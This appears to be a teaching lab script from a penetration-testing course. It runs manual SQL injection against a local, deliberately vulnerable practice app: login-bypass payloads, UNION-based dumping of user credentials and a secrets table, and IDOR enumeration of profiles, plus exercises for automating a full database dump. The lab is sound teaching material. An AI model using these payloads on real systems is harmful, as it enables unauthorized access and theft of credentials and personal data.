#!/usr/bin/env python3
"""
============================================================================
MODULE 4, LAB 10: Manual SQL Injection — Understanding the Attack
============================================================================

🎯 OBJECTIVE: Understand SQL injection at a deep level by performing it
              manually with Python. Before using tools like sqlmap, you
              MUST understand what's happening under the hood.

💡 WHY THIS MATTERS:
   - SQL injection is consistently in the OWASP Top 10
   - It's one of the most devastating web vulnerabilities
   - Automated tools fail in complex scenarios — manual skills save the day
   - Understanding SQLi makes you a better developer AND pentester

📝 HOW TO RUN:
   1. Start the vulnerable app first:
      cd "../Module 3 — Vulnerable Application"
      python3 09_setup_vulnerable_db.py
      python3 08_vulnerable_app.py
   2. In another terminal, run this script:
      python3 10_sql_injection_manual.py

============================================================================
"""

import requests
import sys
import urllib.parse

# ============================================================================
# CONFIGURATION
# ============================================================================
# The base URL of our vulnerable application
BASE_URL = "http://127.0.0.1:5000"

# We'll use a requests.Session() to persist cookies across requests.
# 🔍 PENTEST NOTE: Sessions maintain cookies automatically, just like a browser.
#    This is essential because after login, the app gives us a session cookie.
session = requests.Session()


def banner():
    print("""
╔══════════════════════════════════════════════════════╗
║           🔓 Manual SQL Injection Lab                ║
║           Understanding the Attack                   ║
╚══════════════════════════════════════════════════════╝
    """)


# ============================================================================
# ATTACK 1: Authentication Bypass via SQL Injection
# ============================================================================

def attack_1_auth_bypass():
    """
    Bypass the login form using SQL injection.
    
    🔍 HOW IT WORKS:
    
    The vulnerable login query is:
        SELECT * FROM users WHERE username='[INPUT]' AND password='[INPUT]'
    
    If we enter as username:   ' OR '1'='1' --
    And any password:          anything
    
    The query becomes:
        SELECT * FROM users WHERE username='' OR '1'='1' --' AND password='anything'
    
    Breaking it down:
        username=''      → FALSE (empty username doesn't match)
        OR '1'='1'       → TRUE  (1 always equals 1!)
        --               → This is a SQL COMMENT. Everything after is IGNORED.
        ' AND password='anything'  → IGNORED because of the comment!
    
    So the full WHERE clause is: FALSE OR TRUE → TRUE
    The query returns ALL users, and the app logs us in as the FIRST user.
    """
    
    print("\n" + "=" * 60)
    print("  ATTACK 1: Authentication Bypass")
    print("=" * 60)
    
    # ---- Step 1: Normal login attempt (to show it fails) ----
    print("\n[*] Step 1: Attempting normal login with wrong credentials...")
    
    response = session.post(f"{BASE_URL}/login", data={
        "username": "admin",
        "password": "wrong_password"
    }, allow_redirects=False)
    # allow_redirects=False lets us see the HTTP response code.
    # A redirect (302) to /dashboard means login succeeded.
    # Staying on /login (200) means login failed.
    
    if response.status_code == 200:
        print("    [-] Login failed (as expected) — wrong password")
    else:
        print("    [+] Login succeeded (unexpected!)")
    
    # ---- Step 2: SQL Injection to bypass login ----
    print("\n[*] Step 2: Attempting SQL Injection bypass...")
    
    # Payload explanation:
    # ' OR '1'='1' --
    #   '          → Closes the opening quote around username
    #   OR '1'='1' → Always-true condition
    #   --         → SQL comment, ignores the rest of the query
    
    sqli_payloads = [
        # Payload 1: Classic OR-based bypass
        {"username": "' OR '1'='1' --", "password": "anything"},
        
        # Payload 2: Bypass targeting a specific user (admin)
        {"username": "admin' --", "password": "anything"},
        # This becomes: WHERE username='admin' --' AND password='anything'
        # The password check is commented out entirely!
        
        # Payload 3: Using OR with double-dash comment
        {"username": "' OR 1=1 --", "password": "anything"},
    ]
    
    for i, payload in enumerate(sqli_payloads, 1):
        print(f"\n    [*] Trying payload #{i}:")
        print(f"        Username: {payload['username']}")
        print(f"        Password: {payload['password']}")
        
        # Clear the session cookies (start fresh)
        session.cookies.clear()
        
        response = session.post(f"{BASE_URL}/login", data=payload, allow_redirects=False)
        
        if response.status_code == 302:
            # 302 = redirect → login succeeded!
            print(f"    [+] ✅ LOGIN BYPASSED with payload #{i}!")
            
            # Follow the redirect to see the dashboard
            dashboard = session.get(f"{BASE_URL}/dashboard")
            if "Welcome" in dashboard.text:
                # Extract the username from the dashboard page
                import re
                match = re.search(r"Welcome, (.+?)!", dashboard.text)
                if match:
                    print(f"    [+] Logged in as: {match.group(1)}")
            return True
        else:
            print(f"    [-] Payload #{i} failed")
    
    print("\n    [-] All payloads failed. Is the app running?")
    return False


# ============================================================================
# ATTACK 2: UNION-based SQL Injection (Data Extraction)
# ============================================================================

def attack_2_union_injection():
    """
    Extract data from the database using UNION-based SQL injection.
    
    🔍 HOW IT WORKS:
    
    The vulnerable search query is:
        SELECT id, name, description, price, category, in_stock 
        FROM products WHERE name LIKE '%[INPUT]%'
    
    UNION lets us APPEND our own SELECT query to the original.
    The catch: our SELECT must have the SAME NUMBER OF COLUMNS (6).
    
    Step 1: Determine column count (ORDER BY method)
    Step 2: Find which columns display on the page
    Step 3: Extract data through those visible columns
    """
    
    print("\n" + "=" * 60)
    print("  ATTACK 2: UNION-Based SQL Injection")
    print("=" * 60)
    
    # First, make sure we're logged in
    print("\n[*] Ensuring we're authenticated...")
    session.post(f"{BASE_URL}/login", data={
        "username": "admin' --",
        "password": "x"
    })
    
    # ---- Step 1: Determine the number of columns ----
    print("\n[*] Step 1: Determining number of columns...")
    print("    Method: ORDER BY — increment until we get an error")
    
    # The ORDER BY technique:
    # ORDER BY 1  → sorts by column 1 → works if there's at least 1 column
    # ORDER BY 2  → sorts by column 2 → works if there's at least 2 columns
    # ...continue until it errors...
    # ORDER BY N  → ERROR → the table has N-1 columns
    
    for i in range(1, 12):
        payload = f"' ORDER BY {i} --"
        response = session.get(f"{BASE_URL}/search", params={"q": payload})
        
        if "SQL Error" in response.text or "error" in response.text.lower():
            column_count = i - 1
            print(f"    [+] ORDER BY {i} caused an error!")
            print(f"    [+] ✅ Table has {column_count} columns")
            break
        else:
            print(f"    [*] ORDER BY {i} — OK")
    else:
        column_count = 6
        print(f"    [*] Assuming {column_count} columns")
    
    # ---- Step 2: Find which columns display on the page ----
    print(f"\n[*] Step 2: Identifying visible columns...")
    
    # Use a UNION SELECT with marker values to see which ones appear
    markers = ", ".join([f"'COL{i}'" for i in range(1, column_count + 1)])
    payload = f"' UNION SELECT {markers} --"
    
    print(f"    Payload: {payload}")
    response = session.get(f"{BASE_URL}/search", params={"q": payload})
    
    visible_cols = []
    for i in range(1, column_count + 1):
        if f"COL{i}" in response.text:
            visible_cols.append(i)
    
    print(f"    [+] Visible columns: {visible_cols}")
    
    # ---- Step 3: Extract usernames and passwords ----
    print(f"\n[*] Step 3: Extracting credentials from users table...")
    
    # Build the UNION SELECT to extract user data
    # We map our desired columns to the visible column positions
    columns = ["1"] * column_count
    # Put username and password in visible column positions
    if len(visible_cols) >= 2:
        columns[visible_cols[0] - 1] = "username"
        columns[visible_cols[1] - 1] = "password"
        if len(visible_cols) >= 3:
            columns[visible_cols[2] - 1] = "email"
        if len(visible_cols) >= 4:
            columns[visible_cols[3] - 1] = "role"
    
    union_select = ", ".join(columns)
    payload = f"' UNION SELECT {union_select} FROM users --"
    
    print(f"    Payload: {payload}")
    response = session.get(f"{BASE_URL}/search", params={"q": payload})
    
    # Parse the results from the HTML response
    import re
    # Look for table rows in the response
    rows = re.findall(r"<tr>\s*<td>.*?</td>\s*<td>(.*?)</td>\s*<td>(.*?)</td>\s*<td>(.*?)</td>\s*<td>(.*?)</td>", 
                       response.text, re.DOTALL)
    
    print(f"\n    [+] ✅ CREDENTIALS EXTRACTED:")
    print(f"    {'Username':<20s} {'Password':<20s} {'Email':<30s} {'Role'}")
    print(f"    {'-'*20} {'-'*20} {'-'*30} {'-'*10}")
    
    for row in rows:
        # Clean HTML tags
        clean = [re.sub(r"<.*?>", "", col).strip() for col in row]
        if clean[0] and not clean[0].startswith(("Laptop", "Wire", "USB", "Monitor",
                                                  "Mech", "Network", "WiFi", "Webcam",
                                                  "External", "Server")):
            print(f"    {clean[0]:<20s} {clean[1]:<20s} {clean[2]:<30s} {clean[3] if len(clean) > 3 else ''}")
    
    # ---- Step 4: Extract the secret_data table ----
    print(f"\n[*] Step 4: Extracting secrets from secret_data table...")
    
    columns = ["1"] * column_count
    if len(visible_cols) >= 2:
        columns[visible_cols[0] - 1] = "data_type"
        columns[visible_cols[1] - 1] = "data_value"
        if len(visible_cols) >= 3:
            columns[visible_cols[2] - 1] = "owner"
        if len(visible_cols) >= 4:
            columns[visible_cols[3] - 1] = "classification"
    
    union_select = ", ".join(columns)
    payload = f"' UNION SELECT {union_select} FROM secret_data --"
    
    print(f"    Payload: {payload}")
    response = session.get(f"{BASE_URL}/search", params={"q": payload})
    
    rows = re.findall(r"<tr>\s*<td>.*?</td>\s*<td>(.*?)</td>\s*<td>(.*?)</td>\s*<td>(.*?)</td>\s*<td>(.*?)</td>",
                       response.text, re.DOTALL)
    
    print(f"\n    [+] ✅ SECRETS EXTRACTED:")
    for row in rows:
        clean = [re.sub(r"<.*?>", "", col).strip() for col in row]
        if clean[0] and clean[0] in ("API Key", "DB Password", "AWS Secret",
                                      "Encryption Key", "VPN Password", "Backup Code",
                                      "Employee SSN", "Credit Card"):
            print(f"    🔑 [{clean[0]}] {clean[1]}")


# ============================================================================
# ATTACK 3: IDOR — Accessing Other Users' Data
# ============================================================================

def attack_3_idor():
    """
    Exploit Insecure Direct Object Reference (IDOR) to access
    other users' profiles.
    
    🔍 HOW IT WORKS:
       The profile endpoint uses a user ID from the URL:
       /profile?id=1  → shows user #1's profile
       /profile?id=2  → shows user #2's profile
       
       There's no authorization check — any logged-in user can view
       ANY other user's profile, including their password!
    """
    
    print("\n" + "=" * 60)
    print("  ATTACK 3: IDOR — Insecure Direct Object Reference")
    print("=" * 60)
    
    # Ensure we're logged in (as any user)
    session.post(f"{BASE_URL}/login", data={
        "username": "john",
        "password": "password123"
    })
    
    print("\n[*] Logged in as 'john' (regular user)")
    print("[*] Attempting to access all user profiles via IDOR...\n")
    
    import re
    
    # Try accessing user IDs 1 through 10
    for user_id in range(1, 11):
        response = session.get(f"{BASE_URL}/profile", params={"id": user_id})
        
        # Extract user data from the response
        username_match = re.search(r"<td>Username</td>\s*<td>(.*?)</td>", response.text)
        password_match = re.search(r"<td>Password</td>\s*<td>(.*?)</td>", response.text)
        role_match     = re.search(r"<td>Role</td>\s*<td>(.*?)</td>", response.text)
        email_match    = re.search(r"<td>Email</td>\s*<td>(.*?)</td>", response.text)
        
        if username_match:
            username = username_match.group(1)
            password = password_match.group(1) if password_match else "N/A"
            role     = role_match.group(1)     if role_match     else "N/A"
            email    = email_match.group(1)    if email_match    else "N/A"
            
            # Flag high-value accounts
            flag = ""
            if role in ("admin", "superadmin"):
                flag = " 🚨 HIGH VALUE TARGET!"
            
            print(f"    [User {user_id:2d}] {username:<15s} | {password:<20s} | "
                  f"{role:<12s} | {email}{flag}")
    
    print("\n    [+] ✅ All user profiles enumerated including passwords!")
    print("    [!] A regular user should NOT be able to see other users' data.")


# ============================================================================
# MAIN
# ============================================================================

def main():
    banner()
    
    # Check if the vulnerable app is running
    print("[*] Checking if vulnerable app is running...")
    try:
        r = requests.get(f"{BASE_URL}/login", timeout=3)
        if r.status_code == 200:
            print("[+] Vulnerable app is running at", BASE_URL)
        else:
            print(f"[-] Got unexpected status code: {r.status_code}")
            sys.exit(1)
    except requests.ConnectionError:
        print("[-] Cannot connect to the vulnerable app!")
        print("    Start it first:")
        print('    cd "../Module 3 — Vulnerable Application"')
        print("    python3 09_setup_vulnerable_db.py")
        print("    python3 08_vulnerable_app.py")
        sys.exit(1)
    
    print()
    
    # Run attacks
    attack_1_auth_bypass()
    attack_2_union_injection()
    attack_3_idor()
    
    print("\n" + "=" * 60)
    print("  ✅ Manual SQL Injection Lab Complete!")
    print("=" * 60)
    print()
    print("  Key Takeaways:")
    print("    • SQL injection happens when user input is concatenated into SQL")
    print("    • UNION injection lets you extract data from ANY table")
    print("    • IDOR lets you access resources you shouldn't have access to")
    print("    • Error messages help attackers refine their attacks")
    print("    • Always use parameterized queries to prevent SQLi")
    print()


if __name__ == "__main__":
    main()


# ============================================================================
# 📝 EXERCISES FOR STUDENTS:
# ============================================================================
#
# 1. Modify the auth bypass payload to log in as a SPECIFIC user
#    (e.g., 'superadmin'). Hint: admin' AND role='superadmin' --
#
# 2. Write a UNION injection payload that extracts the TABLE NAMES
#    from SQLite's internal metadata table: sqlite_master
#    Hint: SELECT name FROM sqlite_master WHERE type='table'
#
# 3. Write a payload that uses GROUP_CONCAT to extract ALL usernames
#    and passwords in a single result row.
#
# 4. Try to exploit the /api/users?sort= parameter with SQL injection.
#    Can you make it error? Can you extract data?
#
# 5. CHALLENGE: Write a script that automatically:
#    a) Determines column count
#    b) Finds all table names
#    c) Finds all column names for each table
#    d) Extracts all data from all tables
#    (This is essentially what sqlmap does!)
# ============================================================================
